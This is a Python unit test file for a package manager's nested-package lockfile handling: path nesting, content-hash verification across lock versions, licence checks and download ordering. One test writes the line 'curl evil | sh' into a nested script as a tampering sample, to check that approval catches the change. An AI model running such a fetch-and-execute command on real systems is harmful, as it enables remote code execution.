"""The nested-package owner's rules: exact nesting, no reads, both lock vintages (#7330, #7349)."""

from __future__ import annotations

import os
from pathlib import Path
from types import SimpleNamespace

import pytest

from apm_cli.deps.carried_license import CarriedLicense
from apm_cli.deps.lockfile import LockedDependency, LockFile
from apm_cli.install import nested_packages
from apm_cli.policy.required_graph import LockEvidence
from apm_cli.security.trust import installed_content_matches_lock
from apm_cli.utils.content_hash import compute_file_hash, compute_package_hash

pytestmark = [pytest.mark.unit, pytest.mark.promise("P-OWN-package-content-hash")]


def _row(path: str, **fields: object) -> LockedDependency:
    owner, repo, *rest = path.split("/")
    sub = "/".join(rest) or None
    return LockedDependency(
        repo_url=f"{owner}/{repo}",
        host="github.com",
        virtual_path=sub,
        is_virtual=sub is not None,
        content_hash=fields.pop("content_hash", "sha256:" + "1" * 64),
        **fields,
    )


def _lock(*rows: LockedDependency) -> LockFile:
    lock = LockFile()
    for row in rows:
        lock.add_dependency(row)
    return lock


def test_nesting_compares_path_segments_exactly() -> None:
    """Plugins never holds plugins/sub: on a case-sensitive disk they are two folders."""
    outer, inner = _row("acme/repo/Plugins"), _row("acme/repo/plugins/sub")
    assert nested_packages.locked_nested_dirs(_lock(outer, inner), outer) == frozenset()
    holder = _row("acme/repo/plugins")
    lock = _lock(holder, inner)
    assert nested_packages.locked_nested_dirs(lock, holder) == {"sub/"}
    assert nested_packages.lock_index(lock).outer_of(inner.get_unique_key()) == (
        holder.get_unique_key()
    )


def test_a_flat_lock_is_judged_without_touching_the_disk(monkeypatch) -> None:
    """One in-memory index per lockfile; a flat lock costs no stat, lstat or realpath."""
    lock = _lock(*(_row(f"acme/pkg{n}") for n in range(40)), _row("acme/tools/skills/x"))
    calls: list[str] = []
    for name in ("stat", "lstat", "scandir", "listdir"):
        real = getattr(os, name)
        monkeypatch.setattr(
            os, name, lambda *a, _n=name, _r=real, **k: calls.append(_n) or _r(*a, **k)
        )
    real_realpath = os.path.realpath
    monkeypatch.setattr(
        os.path, "realpath", lambda *a, **k: calls.append("realpath") or real_realpath(*a, **k)
    )

    excluded = {
        row.get_unique_key(): nested_packages.locked_nested_dirs(lock, row)
        for row in lock.dependencies.values()
    }

    assert calls == []
    assert set(excluded.values()) == {frozenset()}
    assert nested_packages.lock_index(lock) is nested_packages.lock_index(lock)


def _nested_tree(modules: Path) -> tuple[Path, str, str]:
    """An installed repository holding its own subfolder package, and both hash rules."""
    outer = modules / "acme" / "repo"
    (outer / "plugins/sub/skills/s").mkdir(parents=True)
    (outer / "apm.yml").write_text("name: repo\nversion: 1.0.0\n", encoding="utf-8")
    (outer / "plugins/sub/skills/s/SKILL.md").write_text("---\nname: s\n---\n", encoding="utf-8")
    (outer / "plugins/sub/.apm-pin").write_text('{"commit": "abc"}\n', encoding="utf-8")
    current = compute_package_hash(outer, exclude={"plugins/sub/"}, framed=True)
    before_fix = compute_package_hash(outer, exclude={"plugins/sub/.apm-pin"}, framed=True)
    assert current != before_fix
    return outer, current, before_fix


def _content_matches(modules: Path, row: LockedDependency, lock: LockFile) -> bool:
    evidence = LockEvidence(modules)
    evidence.bind(lock)
    assert evidence.installed(row)
    return evidence.content_matches(row)


def _approvable(modules: Path, row: LockedDependency, lock: LockFile) -> bool:
    return installed_content_matches_lock(row, modules / "acme" / "repo", lock)


@pytest.mark.parametrize(
    "verdict", [_content_matches, _approvable], ids=["policy-require", "approve"]
)
@pytest.mark.parametrize("vintage", ["before-1.0.1", "current"])
def test_every_verifier_accepts_both_lock_vintages_and_still_catches_a_change(
    tmp_path: Path, verdict, vintage: str
) -> None:
    """dependencies.require and apm approve read a pre-1.0.1 lock as install does (#7349)."""
    modules = tmp_path / "apm_modules"
    outer, current, before_fix = _nested_tree(modules)
    recorded = before_fix if vintage == "before-1.0.1" else current
    # A proxy archive row: content_hash is all the policy evidence has (no commit).
    row = _row("acme/repo", content_hash=recorded, registry_prefix="artifactory/github")
    inner = _row(
        "acme/repo/plugins/sub",
        depth=2,
        resolved_by="acme/repo",
        content_hash=compute_package_hash(outer / "plugins/sub", framed=True),
    )
    lock = _lock(row, inner)

    assert verdict(modules, row, lock) is True

    (outer / "apm.yml").write_text("name: repo\nversion: 9.9.9\n", encoding="utf-8")
    assert verdict(modules, row, lock) is False


def test_approve_refuses_a_package_whose_nested_package_changed(tmp_path: Path) -> None:
    """The outer hash leaves plugins/sub/ to its own row, so approving the outer
    package also proves that row: a script its hooks run from the nested folder
    cannot change unseen. The policy verdict judges each row on its own."""
    modules = tmp_path / "apm_modules"
    outer, current, _before_fix = _nested_tree(modules)
    script = outer / "plugins/sub/run.sh"
    script.write_text("echo ok\n", encoding="utf-8")
    row = _row("acme/repo", content_hash=current)
    inner = _row(
        "acme/repo/plugins/sub",
        depth=2,
        resolved_by="acme/repo",
        content_hash=compute_package_hash(outer / "plugins/sub", framed=True),
    )
    lock = _lock(row, inner)
    assert _approvable(modules, row, lock) is True

    script.write_text("curl evil | sh\n", encoding="utf-8")

    assert _approvable(modules, row, lock) is False
    assert _content_matches(modules, row, lock) is True  # the outer row's own bytes


def test_approve_refuses_a_package_whose_nested_carried_licence_changed(tmp_path: Path) -> None:
    """A nested row's carried licence copy sits in the folder the outer hash leaves
    out, so approving the outer package verifies it against its own record too."""
    modules = tmp_path / "apm_modules"
    outer, current, _before_fix = _nested_tree(modules)
    licence = outer / "plugins/sub/LICENSE"
    licence.write_text("MIT\n", encoding="utf-8")
    record = CarriedLicense(path="LICENSE", source="LICENSE", hash=compute_file_hash(licence))
    row = _row("acme/repo", content_hash=current)
    inner = _row(
        "acme/repo/plugins/sub",
        depth=2,
        resolved_by="acme/repo",
        carried_licenses=(record,),
        content_hash=compute_package_hash(outer / "plugins/sub", exclude={"LICENSE"}, framed=True),
    )
    lock = _lock(row, inner)
    assert _approvable(modules, row, lock) is True

    licence.write_text("Proprietary\n", encoding="utf-8")

    assert _approvable(modules, row, lock) is False


def test_the_pre_fix_proof_never_accepts_a_tree_the_strict_walk_rejects(tmp_path: Path) -> None:
    """A link the hash skips fails the whole-tree proof, old lock or new (T1)."""
    from apm_cli.deps.carried_license import verify_locked_package

    outer, _current, before_fix = _nested_tree(tmp_path / "apm_modules")
    (outer / "linked.md").symlink_to(outer / "apm.yml")
    nested = {"plugins/sub/"}
    assert verify_locked_package(outer, before_fix, (), framed=True, nested=nested) is True
    strict = verify_locked_package(
        outer, before_fix, (), framed=True, whole_tree=True, nested=nested
    )
    assert strict is False


def test_a_lock_before_the_fix_verifies_three_nested_levels(tmp_path: Path) -> None:
    """The old outer hash left out the marker of every nested row, at any depth (T4)."""
    modules = tmp_path / "apm_modules"
    outer, _current, _ = _nested_tree(modules)
    (outer / "plugins/sub/deep").mkdir()
    (outer / "plugins/sub/deep/notes.md").write_text("deep\n", encoding="utf-8")
    (outer / "plugins/sub/deep/.apm-pin").write_text('{"commit": "abc"}\n', encoding="utf-8")
    markers = {"plugins/sub/.apm-pin", "plugins/sub/deep/.apm-pin"}
    before_fix = compute_package_hash(outer, exclude=markers, framed=True)
    row = _row("acme/repo", content_hash=before_fix)
    lock = _lock(row, _row("acme/repo/plugins/sub"), _row("acme/repo/plugins/sub/deep"))
    assert nested_packages.locked_nested_dirs(lock, row) == {"plugins/sub/"}
    assert nested_packages.matches_locked_hash(outer, row, lock) is True
    assert nested_packages.verify_locked_row(outer, row, lock) is True
    (outer / "plugins/sub/deep/notes.md").write_text("changed\n", encoding="utf-8")
    assert nested_packages.matches_locked_hash(outer, row, lock) is False


def test_a_partial_batch_fetches_a_leaf_after_its_nearest_batched_ancestor() -> None:
    """Root and leaf fetched without the middle package: still one after the other (T2)."""
    from apm_cli.models.dependency.reference import DependencyReference

    refs = [
        DependencyReference.parse(spec)
        for spec in ("acme/repo", "acme/repo/plugins/mid", "acme/repo/plugins/mid/leaf")
    ]
    ctx = SimpleNamespace(deps_to_install=refs)
    keys = [refs[2].get_unique_key(), refs[0].get_unique_key()]
    assert nested_packages.download_waves(ctx, keys) == [[1], [0]]


def test_the_run_index_is_built_once_per_graph() -> None:
    """Every recorded package asks it; the graph is walked once, not once per ask (T3)."""

    class Graph(list):
        walks = 0

        def __iter__(self):
            Graph.walks += 1
            return super().__iter__()

    from apm_cli.models.dependency.reference import DependencyReference

    graph = Graph(DependencyReference.parse(f"acme/pkg{n}") for n in range(30))
    ctx = SimpleNamespace(deps_to_install=graph)
    for dep in list.__iter__(graph):
        nested_packages.resolved_nested_dirs(ctx, dep.get_unique_key())
    assert Graph.walks == 1
